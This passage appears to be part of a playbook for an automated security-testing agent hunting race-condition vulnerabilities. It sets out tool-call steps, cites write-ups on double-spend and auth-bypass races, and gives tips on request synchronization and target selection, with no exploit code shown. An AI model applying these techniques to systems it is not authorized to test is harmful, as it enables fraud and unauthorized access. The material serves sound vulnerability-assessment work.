   path; `action="register"` with `max_accounts=2` for the holder and receiver, or `role` for the
   purpose; `action="list"` for ids and roles; `action="reveal"` with `reveal=true` only when a
   login needs the credential; `action="email_check"` with `subject_contains` or `otp_regex` for
   reset and OTP mail; `action="delete"` at the end.
4. `traffic_search` with `host` and `contains` (limit at most 10, page with `page`) for the
   mutation, the baseline pair and the read path; `traffic_get` with the row `id` for the raw
   pair; `traffic_blob` with the `hash` when a pair was truncated. The exact body comes from here,
   never retyped from memory.
5. `insert_assets` with one `endpoint` asset per racy action: `url`, `method`, and `params`
   shaped as `{location: "body"|"query"|"header", name, value, type}`; add the service row when
   the host is new.
6. `browser_session` with `action="open"` then `action="navigate"` and the lease id when the
   client-side pair or WebSocket burst runs in the tester browser; `action="checkpoint"` before
   the burst and `action="screenshot"` after it; `action="har"` to import the HAR from that run,
   because the browser asset gate will not load an off-scope origin. Imported rows are evidence
   through `traffic_search`.
7. `oob_create` with `purpose` and a short `ttl_minutes` when the duplicate side effect is a
   callback, then `oob_hits` with `token`, `after_id` and `wait_seconds` to count callbacks per
   single intent. Two hits for one intent is the duplicate, measured rather than inferred.
8. `record_fact` once per verdict, negatives included: `summary` is the conclusion, `detail` the
   endpoint, invariant, N and synchronization, `evidence` the one line with status, size and body
   hash for control and raced set, `confidence` `observed` or `inferred`, and `facts[]` for a
   batch. Label a blocked endpoint `tested-blocked` with the reason.
9. `report_finding` with `vulnclass="race-condition"`, a `name` of class plus endpoint within 96
   characters, `severity`, `summary`, `evidence` (control, raced set, state delta, arithmetic),
   `description` (root cause in deliverable prose, no tool narration), `impact` (the state changed
   and whose value), `remediation`, `asset_ids`, `intent_id`, and `traffic_refs` with roles
   `baseline`, `proof`, `verification` and `supporting`.
10. `bind_finding_traffic` with the standalone `finding_id` from `report_finding` and the verified
    `traffic_refs`, then `get_finding_traffic` and `update_finding_report` with the
    `evidence_version` actually read; `list_findings` or `list_task_findings` first to confirm the
    invariant is not already reported on another route, verb or channel; `honeypot_check` before a
    registration or lockout-prone loop; `update_finding_escalation` and
    `confirm_finding_escalation` when a chained class raises the impact.

## Corpus basis

Mechanisms above that come from a public write-up, with the record id in `WRITEUP-CORPUS.jsonl`:

| Id | What it establishes here |
|---|---|
| `synack-067` | Balance validation and balance mutation were separate steps with no transactional coupling, so N concurrent requests each validated the same pre-debit balance and each proceeded. Single-request validation was correct, which is why review passed it; the broken assumption is "if each request is valid, the sequence is valid", and the negative balance shows the ledger had no non-negative constraint. Hold the balance at the exact boundary so the arithmetic is unambiguous. |
| `vendor-022` | Validate in one statement and update in another under READ COMMITTED, with no row lock and no serializable isolation: every concurrent request reads the same pre-state, so each check passes and all writes commit. Lost update, write skew and double spend are one mechanism, and "a DB transaction makes the check-then-act atomic" is the assumption to test. |
| `synack-050` | A public auth-bypass CVE turned on winning a race in request handling when the front-end proxy feature was disabled. A race can be the step that reaches an administrative decision, not only a numeric counter; test auth and session paths for the same ordering hazard. |
| `synack-003` | A client-controlled installment count was unbounded server-side and each rounded installment became zero, extinguishing the debt; the invariant `sum(rounded parts) == the whole` broke with no concurrency. Test the boundary arithmetic before the race, then race the transition that applies it. |
| `given-004` | A rejection message can be a success notification: code deciding whether to trust a value must first handle it, and the handling is where the side effect happens. Read state after a 4xx as carefully as after a 2xx; an error path that still wrote is a real interleaving result. |
| `synack-052` | The server evaluated an OTP and returned a verdict but never recorded it in session state; the guard lived in the data plane, not the control plane. For a race, ask which component writes the durable marker and which later trusts it. Client-side success is not a state change. |

## Pro tips

1. Favor HTTP/2 with warmed connections and single-packet synchronization; use last-byte only
   without HTTP/2.
2. Start with N=2, confirm the window, then scale to demonstrate reliability.
3. Target read-modify-write paths and endpoints that accept an idempotency key.
4. Compare REST, GraphQL and WebSocket; protections differ and parity is the bypass.
5. Look for cross-service gaps: queues, jobs, webhooks and retry semantics.
6. Check unique constraints and upsert usage; a pre-insert check is the race, a unique index is
   the fix.
7. Use response timestamps, correlation ids and ledger rows to prove the interleaving.
8. Widen only through the natural path (external call, email, file write); never by adding load.
9. Validate on a production-like latency path; some races need a real backend call to appear.
10. Document a minimal request set with durable impact, and clean up after it.
11. Target state transitions (`pending` to `approved`, trial to paid), not only balances.
12. Test success plus success and success plus failure, so the impossible state is named.
13. Check whether the rate limiter races: can the counter update and the burst interleave?
14. Test background job creation before the "already running" guard row is written.
15. After one endpoint breaks, test every sibling with the same shape.
16. Test across deployment boundaries; load-balanced instances bypass in-process locks.
17. Multi-step authority mutation: change a value between issuance and consumption.
18. Race a refund that restores a counter against new consumption.
19. Async pipeline filesystem race: the gap between staging a file and worker pickup.
20. When a race is not reproducible, record the measured window, the N and the run count; a
    documented negative stops the next hunter from repeating it.

## Summary

Concurrency safety is a property of every path that mutates state, not of the balance endpoint
alone. If any path lacks atomicity, isolation, or idempotency, valid requests will eventually
produce an invalid state. The finding is the competing request set, the state delta with its
arithmetic, and the interleaving you can reproduce; everything else is a timing observation.
